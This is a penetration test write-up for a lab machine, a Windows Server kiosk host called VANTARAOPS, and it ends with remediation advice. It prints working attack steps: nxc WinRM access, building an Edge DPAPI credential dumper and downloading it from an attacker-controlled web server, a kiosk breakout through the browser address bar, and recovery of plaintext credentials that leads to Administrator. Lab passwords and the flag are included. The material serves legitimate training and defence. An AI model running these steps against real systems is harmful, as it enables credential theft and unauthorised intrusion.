# HackSmarter — Edge (10.0.30.211)

## Penetration Test Report

| | |
|---|---|
| **Target** | 10.0.30.211 (`VANTARAOPS`) |
| **OS** | Windows Server 2025, Build 26100 x64 |
| **Domain/Workgroup** | `VantaraOps` (workgroup, not AD domain) |
| **Status** | Fully compromised — Administrator |
| **Difficulty** | Medium |

---

## 1. Executive Summary

The target host `VANTARAOPS` was compromised through a multi-stage attack chain beginning with
a low-privileged WinRM account, pivoting through browser credential theft, a VDI/kiosk breakout,
and a plaintext credential found in a saved PuTTY configuration. This final credential belonged
to a local Administrator-equivalent account, granting full control of the host.

**Chain overview:**

1. Authenticated as `jmorris` over WinRM using supplied lab credentials.
2. Extracted a second credential (`svc_vdi`) from Microsoft Edge's encrypted credential store
   using a custom DPAPI-based tool.
3. Used `svc_vdi` to RDP into a locked-down VDI kiosk session, then broke out of the kiosk shell
   via a "Contact Support" link that invoked `ShellExecute` and launched an unrestricted Edge
   browser.
4. Abused Edge's address bar to spawn `cmd.exe`, obtaining an interactive shell as `svc_vdi`.
5. Located a saved PuTTY session configuration containing a cleartext password for
   `svc_vdi_mgmt`.
6. Confirmed `svc_vdi_mgmt` held local Administrator rights over SMB and WinRM, and used it to
   read `root.txt`.

**Root cause themes:** cleartext credential storage (autologon registry key, PuTTY config),
browser-based credential exposure, an insecure kiosk shell-restriction implementation, and
excessive privilege on a service account.

---

## 2. Scope and Objective

- **Objective:** Gain Administrator-level code execution on 10.0.30.211 and recover `root.txt`.
- **Rules of engagement:** Lab/training environment; supplied low-privilege credentials for
  initial access (`jmorris`) were provided as a starting foothold.

---

## 3. Reconnaissance

### 3.1 Port Scan

Open ports identified via Nmap (`nmap_allports.txt`):

| Port | Service |
|---|---|
| 135 | MSRPC |
| 445 | SMB |
| 3389 | RDP |
| 5985 | WinRM |

### 3.2 SMB Share Enumeration

A public share `\\10.0.30.211\VantaraOps` was discovered with **read/write** access for normal
users. It contained decoy documents organized under IT, HR, Finance, Production, Safety,
Reports, and Templates directories (archived locally under `loot/`). These did not directly
contribute to the compromise but were reviewed for leaked credentials/config data.

### 3.3 Notable Host Configuration

- Autologon was configured for `jmorris` with the password stored in cleartext in the Winlogon
  registry key — a significant finding in isolation, though the supplied credential for this
  engagement made it moot.

---

## 4. Exploitation Chain

### Step 1 — Initial Access via WinRM (jmorris)

Supplied/obtained credentials:

```
jmorris : Fabricat!on2024
```

`jmorris` is a member of **Remote Management Users** only (no local admin rights), but this is
sufficient for WinRM access:

```bash
nxc winrm 10.0.30.211 -u jmorris -p 'Fabricat!on2024'
```

This provided an initial foothold with command execution as a non-privileged user.

---

### Step 2 — Credential Theft from Edge Browser Memory

Microsoft Edge, running under the kiosk service account elsewhere on the host, retains saved
logins that are decryptable within that user's own context via DPAPI. The AES key needed for
decryption is derived from the browser's `Local State` file.

**Tooling:** [EdgeSnapper](https://github.com/Dragkob/EdgeSnapper), compiled locally:

```bash
x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static ...
```

**Delivery:** served from an attacker-controlled web server and pulled down through the existing
WinRM session:

```bash
# Attacker host
python3 -m http.server 8000
```

```powershell
# Via WinRM session as jmorris
Invoke-WebRequest -Uri http://<attacker-ip>:8000/edgeSnapper.exe -OutFile edgeSnapper.exe
```

Running the tool within the session recovered a second set of credentials:

```
svc_vdi : V@ntara#Ops1
```

---

### Step 3 — VDI Kiosk Access and Browser-Based Breakout

`svc_vdi` is **not** a member of Remote Management Users, so WinRM is not available for this
account — RDP (3389) is the available path:

```bash
xfreerdp /v:10.0.30.211 /u:svc_vdi /p:'V@ntara#Ops1' /cert:ignore
```

**Kiosk lockdown observed:**

| Mechanism | Detail |
|---|---|
| Shell replacement | `HKCU\...\Winlogon\Shell` → `VantaraOpsPortal.exe` |
| Lockdown script | `kiosk_lockdown.cmd` sets `DisableTaskMgr=1`, `DisableCMD=1`, `NoRun=1`, `NoLogoff=1`, `DisableLockWorkstation=1` |
| Watchdog | SYSTEM process `VantaraMonitor.exe` restarts/re-foregrounds the portal |
| Source access | Portal binary's source readable at `VantaraOpsPortal.cs` |

**Vulnerability identified:** reviewing `VantaraOpsPortal.cs` showed that the "Contact Support"
link handler calls:

```csharp
this.Topmost = false;
Process.Start(url); // UseShellExecute = true
```

This launches the system's default browser (Edge) **outside** of the kiosk shell restrictions,
in the context of the kiosk session. Critically, Edge retains keyboard focus even when the
kiosk portal visually repaints over it.

**Breakout procedure:**

1. Click **Contact Support** → vendor portal link (`https://support.vantara-industries.com`)
   is opened via `ShellExecute`, launching an unrestricted Edge instance.
2. With Edge focused (even if hidden behind the portal UI), type into the address bar:

   ```
   C:\Windows\System32\cmd.exe
   ```

3. Edge treats this as a local file reference and downloads `cmd.exe` (332 KB).
4. Opening the file from the download notification bubble executes it, yielding an
   **interactive command prompt as `svc_vdi`** (profile: `C:\Users\svc_vdi.VANTARAOPS`).

This fully bypasses `DisableCMD`, `NoRun`, and the shell replacement, since none of these
controls apply to a process launched via a downloaded file executed from the browser UI.

---

### Step 4 — Discovery of Management Credentials

While enumerating the `svc_vdi` profile, note that the domain-suffixed profile path
(`svc_vdi.VANTARAOPS`) is distinct from the non-suffixed `C:\Users\svc_vdi`, which is empty —
an easy miss during enumeration.

Within `C:\Users\svc_vdi.VANTARAOPS\Documents\putty.conf`, a saved PuTTY session stored
connection details in cleartext via `Set-ItemProperty` calls:

```powershell
$session = "VDI-MGMT"
Set-ItemProperty ... -Name HostName -Value "10.10.10.25"
Set-ItemProperty ... -Name UserName -Value "svc_vdi_mgmt"
Set-ItemProperty ... -Name Password -Value "56tyghbn%^TYGHBN"
```

Recovered credentials:

```
svc_vdi_mgmt : 56tyghbn%^TYGHBN
```

---

### Step 5 — Privilege Escalation to Administrator

Testing the recovered credential against the original target confirmed local Administrator
equivalence over both SMB and WinRM:

```bash
nxc smb   10.0.30.211 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
# (Pwn3d!)

nxc winrm 10.0.30.211 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN' -x 'type C:\Users\Administrator\Desktop\root.txt'
```

**Output:**

```
1ts_N0t_a_BuG_1ts_a_F3atur3
vantaraops\svc_vdi_mgmt
```

---

## 5. Proof of Compromise

| Flag | Value |
|---|---|
| `root.txt` | `1ts_N0t_a_BuG_1ts_a_F3atur3` |

> **Note:** No `user.txt` was present on disk for this instance (verified via a recursive search
> under `C:\Users`). Only `C:\Users\Administrator\Desktop\root.txt` existed; the `jmorris`
> credential was supplied out-of-band as the initial foothold rather than recovered as a flag.

---

## 6. Credentials Summary

| Account | Password | Access Level |
|---|---|---|
| `jmorris` | `Fabricat!on2024` | WinRM (Remote Management Users) |
| `svc_vdi` | `V@ntara#Ops1` | RDP (kiosk), SMB share read/write |
| `svc_vdi_mgmt` | `56tyghbn%^TYGHBN` | Local Administrator (SMB/WinRM) |

---

## 7. Root Cause Analysis

| # | Finding | Impact |
|---|---|---|
| 1 | Cleartext autologon password stored in the Winlogon registry key | Direct credential exposure to anyone with local file/registry read access |
| 2 | Edge browser saved credentials decryptable via DPAPI within the owning user's session | Credential theft from a compromised low-privilege session |
| 3 | Kiosk "Contact Support" feature uses `Process.Start` with `UseShellExecute=true` | Full kiosk shell-restriction bypass via unrestricted browser launch |
| 4 | Edge's address bar permits execution of local binaries (`cmd.exe`) via download-and-run | Arbitrary code execution from within a "restricted" session |
| 5 | PuTTY session configuration stored a management credential in cleartext | Lateral/privilege escalation path to Administrator |
| 6 | `Everyone:(RX)` permissions on user profile directories | Increases blast radius of any single-account compromise |

---

## 8. Remediation Recommendations

1. **Credential storage:** Eliminate cleartext credentials from autologon registry keys, saved
   PuTTY sessions, and similar configuration files. Use a credential manager or vault instead.
2. **Browser hardening:** Disable saved password storage for shared/kiosk service accounts, or
   enforce Windows Hello/restricted logon so DPAPI secrets cannot be decrypted outside a
   legitimate interactive user session.
3. **Kiosk shell integrity:** Do not invoke `Process.Start`/`ShellExecute` on external URLs from
   within a locked-down kiosk application. If external links are required, use a sandboxed,
   policy-restricted browser instance with navigation and download controls enforced via Edge
   Group Policy (block `file://` access, disable local file execution from downloads).
3a. Ensure focus-stealing is prevented — a window with `Topmost=false` should not be able to
    hold keyboard input priority over the kiosk shell.
4. **Least privilege:** Service accounts such as `svc_vdi_mgmt` should not hold local
   Administrator rights on hosts they are not explicitly required to manage; scope access via
   least-privilege delegation instead.
5. **File system permissions:** Remove broad `Everyone:(RX)` grants on user profile directories;
   restrict to the owning account and necessary administrative groups.

---

## 9. Supporting Artifacts

Local engagement files referenced in this report:

- `user.txt` — supplied lab credentials
- `nmap_allports.txt` — full port scan output
- `VantaraOpsPortal.cs` — kiosk portal source code (pulled via SMB share)
- `EdgeSnapper/` — compiled DPAPI credential dumper used in Step 2
- `loot/` — mirrored copy of the `VantaraOps` SMB share
- `vdi_out.txt` — `svc_vdi` shell output containing `putty.conf` contents
- `rdp_*.png` — screenshots of the kiosk session and breakout sequence
- `tasks.csv` — scheduled task inventory from the host
